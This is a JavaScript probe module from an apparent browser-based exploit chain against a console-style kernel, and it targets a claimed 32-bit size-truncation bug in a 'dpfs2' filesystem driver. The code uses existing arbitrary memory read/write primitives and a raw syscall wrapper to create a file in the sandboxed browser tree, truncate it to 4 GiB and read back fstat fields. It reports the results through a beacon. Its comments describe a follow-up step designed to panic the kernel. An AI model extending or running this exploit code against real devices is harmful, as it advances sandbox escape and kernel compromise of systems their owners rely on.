// probe553 — PFS/DPFS2 filesystem oracle (P0; safe, no crash).
//
// From research/subagent_pfs_audit.md §6:
//   dpfs2_extend_file (0xffffffff80a020c0) rounds the new size with a 32-bit
//   lea (0x80a0211d) but stores a 64-bit i_size (0x80a02185). For K*2^32 sizes
//   the block delta is zero, so ftruncate(fd, 4 GiB) can leave i_size huge with
//   no blocks allocated. The same class feeds dpfs2_get_blkno's 32-bit lbn
//   truncation (0x80a044f8 / 0x80a045d1) and the get_idblk_offset KASSERT
//   (0x80a04aae).
//
// P0 decides whether the writable jail tree is dpfs2-backed:
//   create a throwaway file, ftruncate(4 GiB), fstat, read st_size/st_blocks.
//   ftruncate=0 and st_size=0x100000000 => dpfs2 is plausible, candidate #1 live.
//   EFBIG/ENOSPC/EINVAL => pfs/ppr_pfs, the dpfs2 class is out for this mount.
// This probe does NOT run P1 (pread at 2^44-1, the deliberate panic).
//
// Paths tried, in order: absolute, relative-to-cwd, bare. The first open that
// returns an fd is used; the file is closed and unlinked at the end.
const P553_SYS = {
  open: 0x5,
  close: 0x6,
  unlink: 0xa,
  fstat: 0xbd,
  ftruncate: 0x1e0,
};
const P553_PATH_ABS = '/user/system/webkit/webbrowser/p0_553';
const P553_PATH_REL = 'user/system/webkit/webbrowser/p0_553';
const P553_PATH_BARE = 'p0_553';

let p553_abs = 0;
let p553_rel = 0;
let p553_bare = 0;
let p553_st = 0;
let p553_fd = -1;
let p553_path = 0;

function p553_str(addr, s) {
  for (let i = 0; i < s.length; i++) write8(addr + i, s.charCodeAt(i));
  write8(addr + s.length, 0);
}

function poc_prepare() {
  p553_abs = malloc(0x80);
  p553_rel = malloc(0x80);
  p553_bare = malloc(0x40);
  p553_st = malloc(0x88);
  p553_str(p553_abs, P553_PATH_ABS);
  p553_str(p553_rel, P553_PATH_REL);
  p553_str(p553_bare, P553_PATH_BARE);
  for (let i = 0; i < 0x88; i++) write8(p553_st + i, 0xcc);
  globalThis.POC_ROUNDS = 2;
}

function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });
  const O_CREAT_RDWR = 0x202; // O_CREAT | O_RDWR
  const MODE = 0x1a4;        // 0644

  if (R === 0) return [
    S(P553_SYS.open, [p553_abs, O_CREAT_RDWR, MODE], 'open_abs'),
    S(P553_SYS.open, [p553_rel, O_CREAT_RDWR, MODE], 'open_rel'),
    S(P553_SYS.open, [p553_bare, O_CREAT_RDWR, MODE], 'open_bare'),
    ER,
  ];

  if (R === 1) {
    if (p553_fd < 0) return [ER];
    return [
      S(P553_SYS.ftruncate, [p553_fd, 0x100000000], 'ftruncate_4g'),
      S(P553_SYS.fstat, [p553_fd, p553_st], 'fstat'),
      ER,
      S(P553_SYS.close, [p553_fd], 'close'),
      S(P553_SYS.unlink, [p553_path], 'unlink'),
    ];
  }
  return [ER];
}

function p553_num(x) {
  if (x === null || x === undefined) return -2;
  return Number(BigInt.asIntN(64, x));
}

function p553_errno(x) {
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p553e'), 0);
  } catch (e) {
    return -1;
  }
}

function p553_u32(off) { return read_uint32(read_memory(p553_st + off, 4, 'p553s'), 0); }
function p553_u64(off) {
  const lo = BigInt(p553_u32(off));
  const hi = BigInt(p553_u32(off + 4));
  return (hi << 32n) | lo;
}
function p553_hex(x) { return '0x' + BigInt.asUintN(64, x).toString(16); }

function poc_done() {
  const v = globalThis.POC_PREV;
  const R = globalThis.POC_ROUND;
  if (R === 0) {
    const a = p553_num(v[1]);
    const r = p553_num(v[2]);
    const b = p553_num(v[3]);
    if (a >= 0) { p553_fd = a; p553_path = p553_abs; }
    else if (r >= 0) { p553_fd = r; p553_path = p553_rel; }
    else if (b >= 0) { p553_fd = b; p553_path = p553_bare; }
    else { p553_fd = -1; p553_path = 0; }
    beacon('P553O', `abs=${a}|rel=${r}|bare=${b}|use=${p553_fd}|errno=${p553_errno(v[4])}`);
    return false;
  }
  if (R === 1) {
    if (p553_fd < 0) { beacon('P553', 'nofd'); return false; }
    const trunc = p553_num(v[1]);
    const fst = p553_num(v[2]);
    const er = p553_errno(v[3]);
    let size = -1n, blocks = -1n, ino = -1n, dev = -1n;
    try {
      size = p553_u64(0x58);   // st_size
      blocks = p553_u64(0x60); // st_blocks
      ino = p553_u64(0x08);    // st_ino
      dev = p553_u64(0x00);    // st_dev
    } catch (e) {}
    beacon(
      'P553',
      `trunc=${trunc}|fstat=${fst}|errno=${er}|size=${p553_hex(size)}|blocks=${p553_hex(blocks)}` +
        `|ino=${p553_hex(ino)}|dev=${p553_hex(dev)}|close=${p553_num(v[4])}|unlink=${p553_num(v[5])}`,
    );
    return false;
  }
  return false;
}

function poc_finish() {}
